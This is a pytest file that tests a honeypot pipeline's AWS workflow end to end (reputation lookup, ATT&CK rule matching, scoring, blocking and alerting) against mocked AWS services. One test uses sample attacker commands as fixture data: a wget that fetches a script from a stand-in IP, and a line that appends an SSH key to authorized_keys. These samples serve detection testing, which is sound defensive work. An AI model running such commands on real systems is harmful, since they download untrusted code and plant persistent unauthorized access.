"""The workflow definition, run end to end against fake AWS (moto).

A tiny interpreter follows statemachine/workflow.asl.json itself (Wait,
Parallel, Task; Parameters, ResultSelector, ResultPath, OutputPath) and calls
the real handlers of hp-reputation, hp-attack-rules, hp-scorer and hp-decide.
So this checks that each step's output is what the next step reads.

Run from the repo root:  python -m pytest infra/live/hub/workflow/tests
"""

from __future__ import annotations

import importlib.util
import json
import re
import sys
from datetime import UTC, datetime
from pathlib import Path

import boto3
import pytest
from moto import mock_aws

ROOT = Path(__file__).resolve().parents[5]
ASL = Path(__file__).resolve().parents[1] / "statemachine" / "workflow.asl.json"
NOW = datetime(2026, 12, 5, 12, 0, tzinfo=UTC)
IP = "203.0.113.45"
SESSION = "euw1-3f9a1c2b7d4e"
BUCKET = "hp-raw-logs-test"
ARN = "arn:aws:lambda:us-east-1:123456789012:function:{}"


def _load(service: str):
    """Import services/<service>/handler.py under a unique name."""
    folder = ROOT / "services" / service
    sys.path.insert(0, str(folder))
    try:
        spec = importlib.util.spec_from_file_location(
            f"{service.replace('-', '_')}_handler", folder / "handler.py"
        )
        module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(module)
        return module
    finally:
        sys.path.remove(str(folder))


reputation = _load("reputation")
attack_rules = _load("attack-rules")
scorer = _load("scorer")
decide = _load("decide")

FUNCTIONS = {
    "reputation_arn": (
        ARN.format("hp-reputation"),
        lambda e: reputation.handler(e, None, now=NOW),
    ),
    "attack_rules_arn": (
        ARN.format("hp-attack-rules"),
        lambda e: attack_rules.handler(e, None),
    ),
    "scorer_arn": (ARN.format("hp-scorer"), lambda e: scorer.handler(e, None, now=NOW)),
    "decide_arn": (ARN.format("hp-decide"), lambda e: decide.handler(e, None, now=NOW)),
}


def definition() -> dict:
    text = ASL.read_text(encoding="utf-8").replace("${wait_seconds}", "75")
    for placeholder, (arn, _) in FUNCTIONS.items():
        text = text.replace("${" + placeholder + "}", arn)
    assert "${" not in text
    return json.loads(text)


# --- A minimal interpreter for the parts of the language this workflow uses --


def _path(data, path: str):
    if path == "$":
        return data
    value = data
    for part in re.findall(r"\.([A-Za-z_][\w-]*)|\[(\d+)\]", path[1:]):
        value = value[part[0]] if part[0] else value[int(part[1])]
    return value


def _fill(template, data):
    if isinstance(template, dict):
        out = {}
        for key, value in template.items():
            if key.endswith(".$"):
                out[key[:-2]] = _path(data, value)
            else:
                out[key] = _fill(value, data)
        return out
    return template


def _set(data, path: str, value):
    if path == "$":
        return value
    copy = json.loads(json.dumps(data))
    keys = path[2:].split(".")
    target = copy
    for key in keys[:-1]:
        target = target.setdefault(key, {})
    target[keys[-1]] = value
    return copy


def run(machine: dict, data):
    by_arn = {arn: call for arn, call in FUNCTIONS.values()}
    name = machine["StartAt"]
    trace = []
    while True:
        state = machine["States"][name]
        trace.append(name)
        if state["Type"] == "Wait":
            result = data
        elif state["Type"] == "Parallel":
            result = [run(branch, data)[0] for branch in state["Branches"]]
            if "ResultSelector" in state:
                result = _fill(state["ResultSelector"], result)
            result = _set(data, state.get("ResultPath", "$"), result)
        elif state["Type"] == "Task":
            params = _fill(state["Parameters"], data)
            payload = json.loads(
                json.dumps(params["Payload"], default=str)
            )  # what Lambda would receive
            result = {
                "Payload": json.loads(
                    json.dumps(by_arn[params["FunctionName"]](payload), default=str)
                )
            }
            result = _path(result, state.get("OutputPath", "$"))
        else:
            raise AssertionError(f"unexpected state type {state['Type']}")
        data = result
        if state.get("End"):
            return data, trace
        name = state["Next"]


# --- Static checks -----------------------------------------------------------


def test_every_transition_exists_and_every_task_retries():
    machine = definition()

    def check(states):
        for name, state in states.items():
            assert state.get("End") or state.get("Next") in states, name
            if state["Type"] == "Task":
                errors = {e for r in state["Retry"] for e in r["ErrorEquals"]}
                assert "Lambda.TooManyRequestsException" in errors, name
            for branch in state.get("Branches", []):
                check(branch["States"])

    check(machine["States"])
    assert machine["States"]["WaitForLateLogs"]["Seconds"] == 75


def test_scorer_retries_its_own_transient_errors():
    errors = {
        e for r in definition()["States"]["Score"]["Retry"] for e in r["ErrorEquals"]
    }
    assert {"SessionNotFound", "ConcurrentUpdate"} <= errors
    assert (
        scorer.SessionNotFound.__name__ in errors
        and scorer.ConcurrentUpdate.__name__ in errors
    )


# --- End to end ----------------------------------------------------------------


@pytest.fixture
def aws(monkeypatch):
    monkeypatch.setenv("AWS_DEFAULT_REGION", "us-east-1")
    monkeypatch.setattr(decide, "ENRICHED_BUCKET", BUCKET)
    monkeypatch.setattr(reputation, "_is_public", lambda a: True)
    alerts = []

    class FakeLambda:
        def invoke(self, **kwargs):
            alerts.append(json.loads(kwargs["Payload"]))
            return {"StatusCode": 202}

    monkeypatch.setattr(decide, "_lambda", lambda: FakeLambda())
    with mock_aws():
        for module in (reputation, attack_rules, scorer, decide):
            module._dynamodb = None
        reputation._key = None
        _tables()
        boto3.client("s3").create_bucket(Bucket=BUCKET)
        yield boto3.resource("dynamodb"), alerts


def _tables():
    db = boto3.resource("dynamodb")

    def table(name, keys, extra=(), indexes=None):
        attrs = {k: "S" for k in keys} | dict(extra)
        spec = {
            "TableName": name,
            "BillingMode": "PAY_PER_REQUEST",
            "KeySchema": [
                {"AttributeName": k, "KeyType": t}
                for k, t in zip(keys, ("HASH", "RANGE"), strict=False)
            ],
            "AttributeDefinitions": [
                {"AttributeName": k, "AttributeType": v} for k, v in attrs.items()
            ],
        }
        if indexes:
            spec["GlobalSecondaryIndexes"] = indexes
        db.create_table(**spec)

    table("hp-events", ["session_id", "event_key"])
    table(
        "hp-sessions",
        ["session_id"],
        {"src_ip": "S", "start_ts": "S"},
        [
            {
                "IndexName": "by-ip",
                "KeySchema": [
                    {"AttributeName": "src_ip", "KeyType": "HASH"},
                    {"AttributeName": "start_ts", "KeyType": "RANGE"},
                ],
                "Projection": {
                    "ProjectionType": "INCLUDE",
                    "NonKeyAttributes": ["sensor", "gated", "verified", "analysis"],
                },
            }
        ],
    )
    table("hp-attackers", ["ip"])
    table("hp-reputation", ["ip"])
    table("hp-unmatched", ["pattern_hash", "item"])


def _parser_wrote(db, commands, login=True, downloads=1):
    """What Member 1's parser writes before it starts the workflow."""
    for i, command in enumerate(commands):
        ts = f"2026-12-05T11:5{i}:00.000000Z"
        db.Table("hp-events").put_item(
            Item={
                "session_id": SESSION,
                "event_key": f"{ts}#cowrie.command.input#{i:08x}",
                "eventid": "cowrie.command.input",
                "ts": ts,
                "data": {"input": command},
            }
        )
    db.Table("hp-sessions").put_item(
        Item={
            "session_id": SESSION,
            "sensor": "euw1",
            "src_ip": IP,
            "day": "2026-12-05",
            "start_ts": "2026-12-05T11:50:00.000000Z",
            "end_ts": "2026-12-05T11:55:00.000000Z",
            "login_success": login,
            "downloads_count": downloads,
            "uploads_count": 0,
            "gated": True,
            "verified": True,
            "geo": {"country": "NL"},
            "schema_version": 1,
        }
    )


START = {
    "session_id": SESSION,
    "sensor": "euw1",
    "src_ip": IP,
    "closed_at": "2026-12-05T11:55:00.000000Z",
    "schema_version": 1,
}


def test_a_malicious_session_is_scored_blocked_and_alerted(aws):
    db, alerts = aws
    # A cached AbuseIPDB answer, as the daily blacklist would leave it.
    db.Table("hp-reputation").put_item(
        Item={
            "ip": IP,
            "abuse_confidence": 100,
            "status": "ok",
            "source": "blacklist",
            "checked_at": "x",
            "expires_at": 2_000_000_000,
        }
    )
    _parser_wrote(
        db,
        [
            "uname -a",
            "wget http://198.51.100.7/x.sh -O /tmp/x.sh",
            "echo ssh-rsa AAAA >> ~/.ssh/authorized_keys",
        ],
    )

    output, trace = run(definition(), START)

    assert trace == ["WaitForLateLogs", "Enrich", "Score", "Decide"]
    assert output == {
        "enriched_key": f"enriched/2026-12-05/{SESSION}.json",
        "blocked": True,
        "alerted": True,
    }
    session = db.Table("hp-sessions").get_item(Key={"session_id": SESSION})["Item"]
    assert (
        session["analysis"]["session_score"]
        == 15 + 22 + 20  # login; T1082 2 + T1105 10 + T1098.004 10; malware
    )  # login, techniques (capped), malware
    attacker = db.Table("hp-attackers").get_item(Key={"ip": IP})["Item"]
    assert (
        attacker["attacker_score"] == 57 + 30 and attacker["block_status"] == "active"
    )
    assert alerts[0]["ip"] == IP and "T1105" in alerts[0]["techniques"]
    record = json.loads(
        boto3.client("s3")
        .get_object(Bucket=BUCKET, Key=output["enriched_key"])["Body"]
        .read()
    )
    assert (
        record["attacker_score"] == 87
        and record["analysis"]["reputation_status"] == "ok"
    )


def test_a_harmless_session_is_scored_and_saved_only(aws):
    db, alerts = aws  # no reputation key: reputation is "unknown"
    _parser_wrote(db, ["echo hello"], login=True, downloads=0)

    output, _ = run(definition(), START)

    assert output["blocked"] is False and output["alerted"] is False and alerts == []
    attacker = db.Table("hp-attackers").get_item(Key={"ip": IP})["Item"]
    assert (
        attacker["attacker_score"] == 15
        and attacker["reputation"]["status"] == "unknown"
    )
    unmatched = db.Table("hp-unmatched").get_item(
        Key={"pattern_hash": "_coverage", "item": "summary"}
    )["Item"]
    assert unmatched["total_commands"] == 1 and unmatched["matched_commands"] == 0
